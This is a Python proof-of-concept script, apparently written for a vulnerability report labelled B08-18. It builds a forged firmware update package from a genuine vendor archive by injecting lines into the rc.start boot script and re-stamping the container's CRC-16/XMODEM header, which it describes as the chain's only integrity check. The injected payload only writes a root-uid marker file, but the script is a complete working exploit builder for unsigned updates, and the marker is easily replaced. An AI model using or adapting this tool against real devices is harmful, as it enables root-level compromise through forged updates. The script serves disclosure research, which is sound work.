#!/usr/bin/env python3
"""mkpoc.py <vendor tar.gz> <output dir>   — build the forged update package for B08-18.

Starting from the genuine vendor package, exactly ONE member of the inner dagpkgark.ldf
container is changed: the boot script rc.start gets four lines (a marker written as root).
Everything else is byte-identical: the XML manifest, the installer `upgrade`, startapp,
imageupgrade.sh, the application `firmware` and `web`. The container header (CRC-16/XMODEM)
is re-stamped exactly as the vendor tool does, which is the only integrity check in the chain.

outer: tar.gz { package, dagpkgark.ldf }
ldf  : 0x30-byte header (big-endian words) + gzip(tar of the 72 package files)
"""
import gzip, hashlib, io, struct, sys, tarfile, time

MARK = ('# --- B08-18 PoC: injected by the attacker into the unsigned update package ---\n'
        'echo "B08-18 PoC: attacker-controlled /flash/etc/rc.start running as uid=$(id -u) user=$(whoami)'
        ' at $(date)" >> /backup/apps/poc_marker.txt\n'
        '# --- end B08-18 PoC ---\n')


def crc16_xmodem(b):
    crc = 0
    for c in b:
        crc ^= c << 8
        for _ in range(8):
            crc = ((crc << 1) ^ 0x1021) & 0xffff if crc & 0x8000 else (crc << 1) & 0xffff
    return crc


def sha(b):
    return hashlib.sha256(b).hexdigest()


vendor, out = sys.argv[1], sys.argv[2]
with tarfile.open(vendor, 'r:gz') as t:
    manifest = t.extractfile('package').read()
    ldf = t.extractfile('dagpkgark.ldf').read()
hdr = bytearray(ldf[:0x30])
payload = gzip.decompress(ldf[0x30:])   # CRC at +0x18 covers ldf[0x30:] itself (the gzip stream)
w = struct.unpack('>12I', bytes(hdr))
assert crc16_xmodem(ldf[0x30:]) == w[6], 'vendor container CRC mismatch'  # CRC covers the stored (gzip) bytes

src = tarfile.open(fileobj=io.BytesIO(payload), mode='r:')
members = src.getmembers()
buf = io.BytesIO()
dst = tarfile.open(fileobj=buf, mode='w', format=tarfile.GNU_FORMAT)
changed, same = [], []
for m in members:
    data = src.extractfile(m).read()
    if m.name == 'rc.start':
        assert data.startswith(b'#!/bin/sh\n')
        new = data.replace(b'#!/bin/sh\n', b'#!/bin/sh\n' + MARK.encode(), 1)
        changed.append((m.name, sha(data), sha(new)))
        data = new
    else:
        same.append(m.name)
    n = tarfile.TarInfo(m.name)
    n.size, n.mode, n.uid, n.gid, n.mtime = len(data), m.mode, 0, 0, m.mtime
    n.type = tarfile.REGTYPE
    dst.addfile(n, io.BytesIO(data))
dst.close()
new_tar = buf.getvalue()
new_payload = gzip.compress(new_tar, 6, mtime=0)

new_hdr = bytearray(hdr)
struct.pack_into('>I', new_hdr, 0x00, len(new_payload))       # +0x00 length (as in the vendor file)
struct.pack_into('>I', new_hdr, 0x18, crc16_xmodem(new_payload))  # +0x18 CRC-16/XMODEM
new_ldf = bytes(new_hdr) + new_payload

outer = io.BytesIO()
with tarfile.open(fileobj=outer, mode='w:gz', compresslevel=6, format=tarfile.GNU_FORMAT) as t:
    for name, data in (('package', manifest), ('dagpkgark.ldf', new_ldf)):
        ti = tarfile.TarInfo(name)
        ti.size, ti.mtime = len(data), 0
        t.addfile(ti, io.BytesIO(data))

poc = outer.getvalue()
open(out + '/poc.tar.gz', 'wb').write(poc)
open(out + '/dagpkgark.ldf', 'wb').write(new_ldf)
open(out + '/vendor.tar.gz', 'wb').write(open(vendor, 'rb').read())
print('members in inner tar: %d (changed: %s)' % (len(members), ', '.join(c[0] for c in changed)))
print('unchanged members: %d' % len(same))
for name, a, b in changed:
    print('  %-8s vendor sha256 %s' % (name, a))
    print('  %-8s forged sha256 %s' % (name, b))
print('vendor  outer sha256 %s (%d bytes)' % (sha(open(vendor, 'rb').read()), len(open(vendor, 'rb').read())))
print('forged  outer sha256 %s (%d bytes)' % (sha(poc), len(poc)))
print('vendor  dagpkgark.ldf sha256 %s  crc16=0x%04x len=0x%x' % (sha(ldf), w[6], w[0]))
print('forged  dagpkgark.ldf sha256 %s  crc16=0x%04x len=0x%x' % (sha(new_ldf), crc16_xmodem(new_payload), len(new_payload)))
